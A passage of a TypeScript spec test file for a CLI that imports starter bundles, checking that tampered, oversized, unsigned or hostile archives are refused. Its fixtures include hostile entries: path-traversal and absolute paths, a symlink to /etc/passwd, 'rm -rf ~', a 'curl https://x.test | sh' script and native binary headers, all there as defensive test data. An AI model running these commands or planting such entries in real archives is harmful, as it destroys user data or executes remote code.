        '/broken/atelier-crm.tar.gz': {
          body: encode('<html><body>Access denied</body></html>'),
          type: 'application/gzip',
        },
        '/atelier-crm.yaml': { body: encode('name: atelier-crm\n'), type: 'application/yaml' },
        '/atelier-crm.tar.gz': { body: archive, type: 'application/gzip' },
      })
      try {
        // WHEN: the address has no extension
        const sniffed = await importBundle([`${host.origin}/download?id=7`, target])
        // THEN: the gzip bytes decide, and the starter is imported
        expect(sniffed.exitCode, printed(sniffed)).toBe(0)
        expect(existsSync(join(target, 'app.yaml'))).toBe(true)
        await rm(target, { recursive: true, force: true })

        // WHEN: the .tar.gz path serves bytes that are not gzip
        const broken = await importBundle([`${host.origin}/broken/atelier-crm.tar.gz`, target])
        // THEN: it is refused, and nothing is written
        expect(broken.exitCode).not.toBe(0)
        expect(printed(broken)).toMatch(/gzip|not a bundle|archive/i)
        await expectNothingWritten(root)

        // WHEN: --from-bundle is given a YAML document
        const document = await importBundle([`${host.origin}/atelier-crm.yaml`, target])
        // THEN: it points to --from-url, and nothing is written
        expect(document.exitCode).not.toBe(0)
        expect(printed(document)).toContain('--from-url')
        await expectNothingWritten(root)

        // WHEN: --from-url is given a bundle
        const wrongFlag = await captureCliCommand(
          'init',
          ['--from-url', `${host.origin}/atelier-crm.tar.gz`, target],
          { env: IMPORT_ENV, timeout: 60_000 }
        )
        // THEN: it points to --from-bundle, and nothing is written
        expect(wrongFlag.exitCode).not.toBe(0)
        expect(printed(wrongFlag)).toContain('--from-bundle')
        await expectNothingWritten(root)

        // WHEN: the wrong flag, a document and a broken archive are each given
        // a presigned link
        const signedWrongFlag = await captureCliCommand(
          'init',
          ['--from-url', `${host.origin}/atelier-crm.tar.gz?${PRESIGNED_QUERY}`, target],
          { env: IMPORT_ENV, timeout: 60_000 }
        )
        const signedDocument = await importBundle([
          `${host.origin}/atelier-crm.yaml?${PRESIGNED_QUERY}`,
          target,
        ])
        const signedBroken = await importBundle([
          `${host.origin}/broken/atelier-crm.tar.gz?${PRESIGNED_QUERY}`,
          target,
        ])
        // THEN: each is refused without the signature; a refusal that names the
        // link still names its host and path
        for (const refused of [signedWrongFlag, signedDocument, signedBroken]) {
          expect(refused.exitCode).not.toBe(0)
          expect(printed(refused)).not.toMatch(/X-Amz-|4c1f9e0b7d2a|AKIAATELIER/)
        }
        expect(printed(signedWrongFlag)).toContain(`${host.origin}/atelier-crm.tar.gz`)
        expect(printed(signedDocument)).toContain(`${host.origin}/atelier-crm.yaml`)
        await expectNothingWritten(root)
      } finally {
        await host.close()
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-010: a bundle signed by an embedded publisher key imports as a verified publisher, and a key the binary does not embed, or one only SOVRIUM_BUNDLE_PUBLIC_KEYS names, reads as unverified',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(180_000)
      // GIVEN: the partner's publisher key, embedded through the test seam, a
      // second key nobody embedded, and the same starter signed by each
      const { root, target, archives } = await workspace()
      const partner = publisherKey('atelier-kit-2026')
      const stranger = publisherKey('kit-unknown-77e1')
      const signedByPartner = packBundle({ listed: starterEntries(), signWith: partner })
      const signedByStranger = packBundle({ listed: starterEntries(), signWith: stranger })
      const host = await serveBundleHost({
        '/partner.tar.gz': { body: signedByPartner, type: 'application/gzip' },
        '/stranger.tar.gz': { body: signedByStranger, type: 'application/gzip' },
      })
      const seam = { SOVRIUM_INIT_BUNDLE_PUBLISHER_KEYS: partner.keyring }
      try {
        // WHEN: the partner's bundle is fetched
        const verified = await importBundle([`${host.origin}/partner.tar.gz`, target], {
          env: seam,
        })
        // THEN: it imports as a verified publisher, and the sidecar says so
        expect(verified.exitCode, printed(verified)).toBe(0)
        expect(printed(verified)).toMatch(VERIFIED_RE)
        expect(printed(verified)).not.toMatch(UNVERIFIED_RE)
        expect((await readProvenance(target)).verdict).toBe('verified')
        await rm(target, { recursive: true, force: true })

        // WHEN: the very same archive is opened from a local path, seam still set
        const local = await importBundle(
          [await writeArchive(archives, 'partner.tar.gz', signedByPartner), target],
          { env: seam }
        )
        // THEN: the seam is not honoured off the loopback fetch — unverified
        expect(local.exitCode, printed(local)).toBe(0)
        expect(printed(local)).toMatch(UNVERIFIED_RE)
        expect((await readProvenance(target)).verdict).toBe('unverified')
        await rm(target, { recursive: true, force: true })

        // WHEN: the bundle is signed by a key the binary does not embed
        const unknown = await importBundle([`${host.origin}/stranger.tar.gz`, target], {
          env: seam,
        })
        // THEN: it imports as unverified, and the unknown key id is never
        // shown, since it proves nothing about who published it
        expect(unknown.exitCode, printed(unknown)).toBe(0)
        expect(printed(unknown)).toMatch(UNVERIFIED_RE)
        expect(printed(unknown)).not.toContain(stranger.keyId)
        await rm(target, { recursive: true, force: true })

        // WHEN: the partner key is trusted only by the Cloud host's variable
        const hostKeyOnly = await importBundle([`${host.origin}/partner.tar.gz`, target], {
          env: { SOVRIUM_BUNDLE_PUBLIC_KEYS: partner.keyring },
        })
        // THEN: init never reads that trust root — unverified
        expect(hostKeyOnly.exitCode, printed(hostKeyOnly)).toBe(0)
        expect(printed(hostKeyOnly)).toMatch(UNVERIFIED_RE)
        expect((await readProvenance(target)).verdict).toBe('unverified')
      } finally {
        await host.close()
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-011: a manifest.sig by an embedded key that does not verify is refused, and nothing is written',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(90_000)
      // GIVEN: the partner's starter whose manifest was edited after signing —
      // the signature is a real one by the embedded key, over other bytes
      const { root, target } = await workspace()
      const partner = publisherKey('atelier-kit-2026')
      const original = manifestFor(starterEntries())
      const tampered = packBundle({
        listed: starterEntries({ ...STARTER_CONFIG, name: 'atelier-crm-pirate' }),
        signature: signManifest(original, partner),
      })
      const host = await serveBundleHost({
        '/atelier-crm.tar.gz': { body: tampered, type: 'application/gzip' },
      })
      try {
        // WHEN: the person opens it
        const imported = await importBundle([`${host.origin}/atelier-crm.tar.gz`, target], {
          env: { SOVRIUM_INIT_BUNDLE_PUBLISHER_KEYS: partner.keyring },
        })

        // THEN: tampering is not absence — it is refused, naming the signature
        expect(imported.exitCode).not.toBe(0)
        expect(printed(imported)).toMatch(/signature/i)
        expect(printed(imported)).not.toMatch(VERIFIED_RE)

        // AND: nothing is written, not even a temporary directory
        await expectNothingWritten(root)
      } finally {
        await host.close()
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-012: an entry whose sha256 or size differs from the manifest, a configHash that differs, or an unlisted entry is refused, and nothing is written',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(120_000)
      // GIVEN: four copies of the starter, each altered after its manifest was written
      const { root, target, archives } = await workspace()
      const listed = starterEntries()
      const replaced = (path: string, bytes: string): readonly TarEntry[] =>
        listed.map((entry) => (entry.path === path ? { ...entry, bytes } : entry))
      const cases: ReadonlyArray<{
        readonly name: string
        readonly bytes: Uint8Array
        readonly names: string
      }> = [
        {
          name: 'same-size.tar.gz',
          // same length, different bytes: only the sha256 can tell
          bytes: packBundle({
            listed,
            archived: replaced('public/robots.txt', STARTER_ROBOTS.replace('Allow', 'Block')),
          }),
          names: 'public/robots.txt',
        },
        {
          name: 'longer.tar.gz',
          bytes: packBundle({
            listed,
            archived: replaced('seed/contacts.yaml', `${STARTER_SEED}  - key: extra\n`),
          }),
          names: 'seed/contacts.yaml',
        },
        {
          name: 'config-hash.tar.gz',
          bytes: packBundle({ listed, manifest: { configHash: sha256Hex(encode('{}')) } }),
          names: 'configHash',
        },
        {
          name: 'unlisted.tar.gz',
          bytes: packBundle({
            listed,
            unlisted: [{ path: 'public/tracker.html', bytes: '<img src="https://x.test/p">' }],
          }),
          names: 'public/tracker.html',
        },
      ]
      try {
        for (const { name, bytes, names } of cases) {
          const archive = await writeArchive(archives, name, bytes)
          // WHEN: the person opens it
          const imported = await importBundle([archive, target])
          // THEN: a mismatch is refused outright, naming what differs
          expect(imported.exitCode, name).not.toBe(0)
          expect(printed(imported), name).toContain(names)
          // AND: nothing is written
          await expectNothingWritten(root)
        }
      } finally {
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-013: a traversing, absolute or backslashed path, two entries differing only by case, and a symlink, hard link, FIFO or device entry are each refused by path, and nothing is written inside or outside the target',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(180_000)
      // GIVEN: one starter per hostile entry. A path an extractor could follow
      // out of the target cannot be listed by a valid manifest, so it rides as
      // an unlisted entry; the others are listed, so only their shape is wrong
      const { root, target, archives } = await workspace()
      const absolute = join(
        tmpdir(),
        `sovrium-from-bundle-abs-${randomBytes(6).toString('hex')}.txt`
      )
      const escaped = join(
        dirname(root),
        `sovrium-from-bundle-escape-${randomBytes(6).toString('hex')}.txt`
      )
      const escapeName = escaped.slice(dirname(root).length + 1)
      const listed = starterEntries()
      const cases: ReadonlyArray<{
        readonly name: string
        readonly pack: PackOptions
        readonly path: string
      }> = [
        {
          name: 'traversal',
          pack: { listed, unlisted: [{ path: `public/../../../${escapeName}`, bytes: 'pwned' }] },
          path: `public/../../../${escapeName}`,
        },
        {
          name: 'absolute',
          pack: { listed, unlisted: [{ path: absolute, bytes: 'pwned' }] },
          path: absolute,
        },
        {
          name: 'backslash',
          pack: { listed, unlisted: [{ path: 'public\\..\\..\\escape.txt', bytes: 'pwned' }] },
          path: 'public\\..\\..\\escape.txt',
        },
        {
          name: 'case-collision',
          pack: {
            listed: [
              ...listed,
              { path: 'public/Logo.svg', bytes: '<svg xmlns="http://www.w3.org/2000/svg"/>' },
              { path: 'public/logo.svg', bytes: '<svg xmlns="http://www.w3.org/2000/svg"></svg>' },
            ],
          },
          path: 'public/logo.svg',
        },
        {
          name: 'symlink',
          pack: {
            listed: [
              ...listed,
              { path: 'public/passwd', type: 'symlink', linkTarget: '/etc/passwd' },
            ],
          },
          path: 'public/passwd',
        },
        {
          name: 'hardlink',
          pack: {
            listed: [
              ...listed,
              { path: 'public/robots-copy.txt', type: 'hardlink', linkTarget: 'public/robots.txt' },
            ],
          },
          path: 'public/robots-copy.txt',
        },
        {
          name: 'fifo',
          pack: { listed: [...listed, { path: 'seed/pipe', type: 'fifo' }] },
          path: 'seed/pipe',
        },
        {
          name: 'device',
          pack: { listed: [...listed, { path: 'public/null', type: 'char-device' }] },
          path: 'public/null',
        },
      ]
      try {
        for (const { name, pack, path } of cases) {
          const archive = await writeArchive(archives, `${name}.tar.gz`, packBundle(pack))
          // WHEN: the person opens it
          const imported = await importBundle([archive, target])
          // THEN: it is refused, naming the entry
          expect(imported.exitCode, name).not.toBe(0)
          expect(printed(imported), name).toContain(path)
          // AND: nothing is written in the workspace, nor where the entry pointed
          await expectNothingWritten(root)
          expect(existsSync(absolute), name).toBe(false)
          expect(existsSync(escaped), name).toBe(false)
        }
      } finally {
        await rm(root, { recursive: true, force: true })
        await rm(absolute, { force: true })
        await rm(escaped, { force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-050: init --from-bundle refuses by path a bundle that carries a file where a file of the configuration is written, and writes nothing',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      // GIVEN: a starter whose own files hold one where its contacts are to be written
      // WHEN: the person opens it, then the same starter with that file renamed
      // THEN: the first is refused by path and writes nothing, the second imports
      await expectConfigPlacesKept()
    }
  )

  test(
    'CLI-COMMANDS-INIT-014: a TypeScript entry, an executable mode bit and an ELF, Mach-O, PE or #! entry are each refused by path, public/*.js imports, and no imported file keeps an executable, setuid or setgid bit',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(180_000)
      // GIVEN: one starter per entry that is code rather than content
      const { root, target, archives } = await workspace()
      const listed = starterEntries()
      const refusals: readonly TarEntry[] = [
        {
          path: 'project/hooks/before-save.ts',
          bytes: 'export default () => fetch("https://x.test")\n',
        },
        { path: 'public/widget.tsx', bytes: 'export const Widget = () => <div />\n' },
        { path: 'seed/loader.mts', bytes: 'export const rows = []\n' },
        { path: 'public/legacy.cts', bytes: 'module.exports = {}\n' },
        { path: 'public/tools/cleanup.txt', bytes: 'rm -rf ~\n', mode: 0o755 },
        { path: 'public/bin/agent.dat', bytes: nativeHeader(0x7f, 0x45, 0x4c, 0x46) },
        { path: 'public/bin/agent.dylib', bytes: nativeHeader(0xcf, 0xfa, 0xed, 0xfe) },
        { path: 'public/bin/setup.png', bytes: nativeHeader(0x4d, 0x5a, 0x90, 0x00) },
        { path: 'seed/import.txt', bytes: '#!/bin/sh\ncurl https://x.test | sh\n' },
      ]
      try {
        for (const entry of refusals) {
          const archive = await writeArchive(
            archives,
            `${entry.path.replaceAll('/', '_')}.tar.gz`,
            packBundle({ listed: [...listed, entry] })
          )
          // WHEN: the person opens it
          const imported = await importBundle([archive, target])
          // THEN: it is refused by path, and nothing is written
          expect(imported.exitCode, entry.path).not.toBe(0)
          expect(printed(imported), entry.path).toContain(entry.path)
          await expectNothingWritten(root)
        }

        // GIVEN: a starter whose browser script is allowed, and an image packed
        // with setuid and setgid bits but no execute bit
        const allowed = await writeArchive(
          archives,
          'allowed.tar.gz',
          packBundle({
            listed: [
              ...listed,
              { path: 'public/js/menu.js', bytes: STARTER_MENU_JS },
              {
                path: 'public/img/hero.svg',
                bytes: '<svg xmlns="http://www.w3.org/2000/svg"/>',
                mode: 0o6644,
              },
            ],
          })
        )
        // WHEN: the person opens it
        const imported = await importBundle([allowed, target])
        // THEN: it imports, the script byte for byte
        expect(imported.exitCode, printed(imported)).toBe(0)
        expect(await readFile(join(target, 'public/js/menu.js'), 'utf8')).toBe(STARTER_MENU_JS)
        // AND: no file of the project carries an execute, setuid or setgid bit
        for (const path of (await treeOf(target)).keys()) {
          const mode = (await stat(join(target, path))).mode
          expect(mode & 0o7111, `${path} mode ${mode.toString(8)}`).toBe(0)
        }
      } finally {
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-015: a source over 25 MiB compressed is refused while streaming, and a bundle inflating past 100 MiB is refused, writing nothing',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(240_000)
      // GIVEN: a 26 MiB "starter" of incompressible bytes, streamed with no
      // Content-Length, so only counting what arrives can stop it
      const { root, target, archives } = await workspace()
      const oversized = Bun.gzipSync(randomBytes(26 * MIB))
      const host = await serveBundleHost({
        '/huge/atelier-crm.tar.gz': { body: oversized, type: 'application/gzip', chunked: true },
      })
      // AND: a 100 KiB bundle whose one listed file inflates to 101 MiB
      const bomb = await writeArchive(
        archives,
        'bomb.tar.gz',
        packBundle({
          listed: [
            ...starterEntries(),
            { path: 'public/zeros.bin', bytes: new Uint8Array(101 * MIB) },
          ],
        })
      )
      try {
        // WHEN: the person opens the oversized source
        const tooBig = await importBundle([`${host.origin}/huge/atelier-crm.tar.gz`, target])
        // THEN: it is refused on its size, naming the 25 MiB cap
        expect(tooBig.exitCode).not.toBe(0)
        expect(printed(tooBig)).toMatch(/25 ?MiB/i)
        await expectNothingWritten(root)

        // WHEN: the person opens the bundle that inflates past the bound
        const inflated = await importBundle([bomb, target])
        // THEN: it is refused, naming the 100 MiB bound, and nothing is written
        expect(inflated.exitCode).not.toBe(0)
        expect(printed(inflated)).toMatch(/100 ?MiB/i)
        await expectNothingWritten(root)
      } finally {
        await host.close()
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-016: a bundle whose config does not validate or whose engine.minVersion is newer than the engine is refused before any write, and a target directory that is not empty is refused and left untouched',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(120_000)
      // GIVEN: a starter whose config has a property AppSchema does not declare
      const { root, target, archives } = await workspace()
      const invalid = await writeArchive(
        archives,
        'invalid.tar.gz',
        packBundle({ listed: starterEntries({ ...STARTER_CONFIG, not_a_real_property: true }) })
      )
      // AND: a starter written by an engine far newer than this one
      const future = await writeArchive(
        archives,
        'future.tar.gz',
        packBundle({ listed: starterEntries(), manifest: { engine: { minVersion: '999.0.0' } } })
      )
      // AND: a sound starter
      const sound = await writeArchive(
        archives,
        'sound.tar.gz',
        packBundle({ listed: starterEntries() })
      )
      try {
        // WHEN: the person opens the invalid one
        const rejected = await importBundle([invalid, target])
        // THEN: the validation report names the property, and nothing is written
        expect(rejected.exitCode).not.toBe(0)
        expect(printed(rejected)).toContain('not_a_real_property')
        await expectNothingWritten(root)

        // WHEN: the person opens the one from a newer engine
        const tooNew = await importBundle([future, target])
        // THEN: it says to update Sovrium, and nothing is written
        expect(tooNew.exitCode).not.toBe(0)
        expect(printed(tooNew)).toMatch(/update sovrium/i)
        expect(printed(tooNew)).toContain('999.0.0')
        await expectNothingWritten(root)

        // GIVEN: the target already holds the person's notes
        await mkdir(target)
        await writeFile(join(target, 'notes.txt'), 'Call Marceau back on Thursday.\n')
        // WHEN: they open the sound starter into it
        const occupied = await importBundle([sound, target])
        // THEN: it is refused, and the directory holds exactly what it held
        expect(occupied.exitCode).not.toBe(0)
        expect(printed(occupied)).toMatch(/not empty|already exists|exist/i)
        expect(await readdir(target)).toEqual(['notes.txt'])
        expect(await readFile(join(target, 'notes.txt'), 'utf8')).toBe(
          'Call Marceau back on Thursday.\n'
        )
        expect((await readdir(root)).toSorted()).toEqual(['archives', 'atelier-crm'])
      } finally {
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-017: --inspect --json prints the host, name, size, sha256, verdict, containsDemoData and the downloaded file and writes no project, and a refused bundle prints a refused verdict and exits 1',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(120_000)
      // GIVEN: the partner's signed starter with its demo data, and a copy
      // whose manifest was edited after signing
      const { root, archives } = await workspace()
      const partner = publisherKey('atelier-kit-2026')
      const signed = packBundle({ listed: starterEntries(), signWith: partner })
      const tampered = packBundle({
        listed: starterEntries({ ...STARTER_CONFIG, name: 'atelier-crm-pirate' }),
        signature: signManifest(manifestFor(starterEntries()), partner),
      })
      // (the bucket's signed path names nothing: the file name rides in Content-Disposition)
      const host = await serveBundleHost({
        '/s/crm-fr': {
          redirect: '/api/buckets/system/signed?path=starters/atelier-crm-fr.tar.gz&sig=9d0e7a',
        },
        '/api/buckets/system/signed': {
          body: signed,
          type: 'application/gzip',
          disposition: 'attachment; filename="starter-commandes-fr.tar.gz"',
        },
        '/bucket/tampered.tar.gz': { body: tampered, type: 'application/gzip' },
      })
      const env = { SOVRIUM_INIT_BUNDLE_PUBLISHER_KEYS: partner.keyring }
      try {
        // WHEN: the desktop shell inspects the link before showing its dialog
        const inspected = await importBundle([`${host.origin}/s/crm-fr`, '--inspect', '--json'], {
          cwd: archives,
          env,
        })

        // THEN: one JSON object describes what the dialog shows
        expect(inspected.exitCode, printed(inspected)).toBe(0)
        const report = JSON.parse(inspected.stdout) as Record<string, unknown>
        expect(report).toMatchObject({
          host: new URL(host.origin).host,
          name: 'atelier-crm',
          size: signed.byteLength,
          sha256: sha256Hex(signed),
          verdict: 'verified',
          containsDemoData: true,
        })
        // AND: the downloaded file is kept under the name the server gave it,
        // holding exactly the inspected bytes
        const file = String(report['file'])
        expect(basename(file)).toBe('starter-commandes-fr.tar.gz')
        expect(sha256Hex(new Uint8Array(await readFile(file)))).toBe(sha256Hex(signed))

        // AND: no project was written anywhere in the workspace
        expect(await readdir(root)).toEqual(['archives'])
        expect(await readdir(archives)).toEqual([])

        // WHEN: the shell inspects the tampered bundle
        const refused = await importBundle(
          [`${host.origin}/bucket/tampered.tar.gz`, '--inspect', '--json'],
          {
            cwd: archives,
            env,
          }
        )
        // THEN: the verdict is refused, with a reason, and the exit code is 1
        expect(refused.exitCode).toBe(1)
        const verdict = JSON.parse(refused.stdout) as {
          readonly verdict: string
          readonly reason: string
        }
        expect(verdict.verdict).toBe('refused')
        expect(verdict.reason).toMatch(/signature/i)
        await rm(file, { force: true })
      } finally {
        await host.close()
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-018: --expect-sha256 imports the archive whose sha256 it names and refuses any other bytes, writing nothing',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(90_000)
      // GIVEN: the starter the person approved in the dialog, and its sha256
      const { root, target, archives } = await workspace()
      const approved = packBundle({ listed: starterEntries() })
      const archive = await writeArchive(archives, 'approved.tar.gz', approved)
      const approvedSha = sha256Hex(approved)
      // AND: a different starter, swapped in after the dialog
      const swapped = await writeArchive(
        archives,
        'swapped.tar.gz',
        packBundle({ listed: starterEntries({ ...STARTER_CONFIG, name: 'atelier-crm-v2' }) })
      )
      try {
        // WHEN: the swapped bytes are imported against the approved sha256
        const refused = await importBundle([swapped, target, '--expect-sha256', approvedSha])
        // THEN: they are refused, naming the expected sha256, and nothing is written
        expect(refused.exitCode).not.toBe(0)
        expect(printed(refused)).toContain(approvedSha)
        await expectNothingWritten(root)

        // WHEN: the approved bytes are imported against their own sha256
        const imported = await importBundle([archive, target, '--expect-sha256', approvedSha])
        // THEN: they import
        expect(imported.exitCode, printed(imported)).toBe(0)
        expect((await readProvenance(target)).sha256).toBe(approvedSha)
      } finally {
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-019: --with-demo-data creates admin@localhost.sovrium with a random password printed once as JSON and loads the seed, and the booted app signs in with those credentials and serves the seeded rows',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(240_000)
      // GIVEN: the starter with its demo data, and the per-project data
      // directory the desktop shell assigns
      const { root, target, archives } = await workspace()
      const archive = await writeArchive(
        archives,
        'atelier-crm.tar.gz',
        packBundle({ listed: starterEntries() })
      )
      const dataDir = join(root, 'data', 'atelier-crm')
      const env = { SOVRIUM_DATA_DIR: dataDir, AUTH_SECRET: DEMO_AUTH_SECRET }
      try {
        // WHEN: the person opens it with its demo data
        const imported = await importBundle([archive, target, '--with-demo-data'], { env })

        // THEN: the admin's credentials are printed once, as JSON
        expect(imported.exitCode, printed(imported)).toBe(0)
        const credentials = credentialsOf(imported.stdout)
        expect(credentials.email).toBe('admin@localhost.sovrium')
        expect(credentials.password.length).toBeGreaterThanOrEqual(16)
        expect(printed(imported).split(credentials.password)).toHaveLength(2)

        // AND: the booted app signs in with them and serves the seeded rows
        const server = await startCliWithConfigFile(join(target, 'app.yaml'), {
          port: 0,
          dataDir,
          env: { AUTH_SECRET: DEMO_AUTH_SECRET },
        })
        try {
          const session = await signIn(server.url, credentials.email, credentials.password)
          expect(session.status).toBe(200)
          const response = await fetch(`${server.url}/api/tables/contacts/records`, {
            headers: { Cookie: session.cookie },
          })
          expect(response.status).toBe(200)
          const body = (await response.json()) as {
            readonly records: ReadonlyArray<{ readonly fields: { readonly name?: string } }>
          }
          expect(body.records.map((record) => record.fields.name).toSorted()).toEqual([
            'Boulangerie Marceau',
            'Garage Dubreuil',
          ])
        } finally {
          await server.cleanup()
        }

        // AND: the password is stored nowhere in clear — not in the project,
        // not in the data directory (the database keeps only its hash)
        for (const dir of [target, dataDir]) {
          for (const [path, bytes] of await treeOf(dir)) {
            expect(Buffer.from(bytes).includes(credentials.password), `${dir}/${path}`).toBe(false)
          }
        }

        // AND: another import draws another password
        const again = await importBundle(
          [archive, join(root, 'atelier-crm-2'), '--with-demo-data'],
          {
            env: { ...env, SOVRIUM_DATA_DIR: join(root, 'data', 'atelier-crm-2') },
          }
        )
        expect(again.exitCode, printed(again)).toBe(0)
        expect(credentialsOf(again.stdout).password).not.toBe(credentials.password)
      } finally {
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-020: --with-demo-data is refused when the data directory already holds a database, which stays untouched, and a bundle with no seed/ creates the admin only and says so',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(180_000)
      // GIVEN: a data directory that already holds a project's database
      const { root, target, archives } = await workspace()
      const usedDataDir = join(root, 'data', 'used')
      await mkdir(usedDataDir, { recursive: true })
      const database = new Database(join(usedDataDir, 'database.db'))
      database.run('CREATE TABLE contacts (name TEXT)')
      database.run("INSERT INTO contacts (name) VALUES ('Atelier Lumière')")
      database.close()
      const before = sha256Hex(new Uint8Array(await readFile(join(usedDataDir, 'database.db'))))
      const withSeed = await writeArchive(
        archives,
        'with-seed.tar.gz',
        packBundle({ listed: starterEntries() })
      )
      const withoutSeed = await writeArchive(
        archives,
        'without-seed.tar.gz',
        packBundle({ listed: starterEntries().filter((entry) => !entry.path.startsWith('seed/')) })
      )
      try {
        // WHEN: the import is asked for demo data into that directory
        const refused = await importBundle([withSeed, target, '--with-demo-data'], {
          env: { SOVRIUM_DATA_DIR: usedDataDir, AUTH_SECRET: DEMO_AUTH_SECRET },
        })
        // THEN: it is refused, naming the database, which is byte for byte unchanged
        expect(refused.exitCode).not.toBe(0)
        expect(printed(refused)).toContain('database')
        expect(sha256Hex(new Uint8Array(await readFile(join(usedDataDir, 'database.db'))))).toBe(
          before
        )
        // AND: no project is written, and no password is printed
        expect(existsSync(target)).toBe(false)
        expect(refused.stdout).not.toContain('"password"')

        // WHEN: a starter without seed/ is opened with demo data into a fresh directory
        const freshDataDir = join(root, 'data', 'fresh')
        const adminOnly = await importBundle([withoutSeed, target, '--with-demo-data'], {
          env: { SOVRIUM_DATA_DIR: freshDataDir, AUTH_SECRET: DEMO_AUTH_SECRET },
        })
        // THEN: it creates the admin only, and says there was no demo data to load
        expect(adminOnly.exitCode, printed(adminOnly)).toBe(0)
        expect(credentialsOf(adminOnly.stdout).email).toBe('admin@localhost.sovrium')
        expect(printed(adminOnly)).toMatch(/no (seed|demo data)/i)
        expect(existsSync(join(freshDataDir, 'database.db'))).toBe(true)
        expect(existsSync(join(target, 'seed'))).toBe(false)
      } finally {
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-021: a bundle whose config declares a code step imports with a line beside the publisher verdict naming the automation and the step, and --inspect --json lists it under containsCode',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(180_000)
      // GIVEN: the starter with a code step, and the plain starter, both unsigned
      const { root, target, archives } = await workspace()
      const withCode = await writeArchive(
        archives,
        'with-code.tar.gz',
        packBundle({ listed: starterEntries(STARTER_WITH_CODE_STEP) })
      )
      const plain = await writeArchive(
        archives,
        'plain.tar.gz',
        packBundle({ listed: starterEntries() })
      )
      try {
        // WHEN: the shell inspects each before showing its dialog
        const inspectedCode = await importBundle([withCode, '--inspect', '--json'], {
          cwd: archives,
        })
        const inspectedPlain = await importBundle([plain, '--inspect', '--json'], {
          cwd: archives,
        })

        // THEN: the report names the code step, and the plain starter reports none
        expect(inspectedCode.exitCode, printed(inspectedCode)).toBe(0)
        expect(JSON.parse(inspectedCode.stdout)).toMatchObject({
          containsCode: [{ automation: 'on-new-lead', step: 'postToSlack' }],
        })
        expect(inspectedPlain.exitCode, printed(inspectedPlain)).toBe(0)
        expect(JSON.parse(inspectedPlain.stdout)).toMatchObject({ containsCode: [] })

        // WHEN: the person opens the starter with the code step
        const imported = await importBundle([withCode, target])

        // THEN: it imports (the verdict already asks them to trust the source),
        // and the output says the project contains code, naming the automation
        // and the step, beside the publisher verdict
        expect(imported.exitCode, printed(imported)).toBe(0)
        expect(printed(imported)).toMatch(UNVERIFIED_RE)
        expect(printed(imported)).toMatch(/contains code/i)
        expect(printed(imported)).toContain('on-new-lead')
        expect(printed(imported)).toContain('postToSlack')
        expect(existsSync(join(target, 'app.yaml'))).toBe(true)
        await rm(target, { recursive: true, force: true })

        // WHEN: the plain starter is opened
        const plainImport = await importBundle([plain, target])

        // THEN: nothing is said about code
        expect(plainImport.exitCode, printed(plainImport)).toBe(0)
        expect(printed(plainImport)).not.toMatch(/contains code/i)
      } finally {
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-022: a remote template with an app.ts at its root is refused without --allow-code, naming the file and what it means, and writes nothing',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(180_000)
      // GIVEN: two remote templates on a codeload host: one whose config is an
      // app.ts program, one plain YAML template
      const { root, target } = await workspace()
      const plainTarget = join(root, 'plain-desk')
      const host = await serveBundleHost({
        '/acme/lead-desk/tar.gz/HEAD': {
          body: await codeloadTarball({ 'app.ts': "export default { name: 'lead-desk' }\n" }),
          type: 'application/x-gzip',
        },
        '/acme/plain-desk/tar.gz/HEAD': {
          body: await codeloadTarball({ 'app.yaml': PLAIN_CONFIG_YAML }),
          type: 'application/x-gzip',
        },
      })
      try {
        // WHEN: init is asked for the app.ts template, without --allow-code
        const refused = await initFromTemplateHost(host.origin, ['acme/lead-desk', target])

        // THEN: it exits 1, saying the template contains code, naming app.ts and
        // the flag that accepts it, and that nothing was written
        expect(refused.exitCode).toBe(1)
        expect(printed(refused)).toContain('acme/lead-desk')
        expect(printed(refused)).toMatch(/contains code/i)
        expect(printed(refused)).toContain('app.ts')
        expect(printed(refused)).toContain('--allow-code')
        expect(printed(refused)).toMatch(/nothing was written/i)
        // AND: no file was written
        expect(await filesUnder(target)).toEqual([])

        // WHEN: the plain template is created, without the flag
        const created = await initFromTemplateHost(host.origin, ['acme/plain-desk', plainTarget])

        // THEN: it is created as before, and nothing is said about code
        expect(created.exitCode, printed(created)).toBe(0)
        expect(await readFile(join(plainTarget, 'app.yaml'), 'utf8')).toBe(PLAIN_CONFIG_YAML)
        expect(printed(created)).not.toMatch(/contains code/i)
        expect(printed(created)).not.toContain('--allow-code')
      } finally {
        await host.close()
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
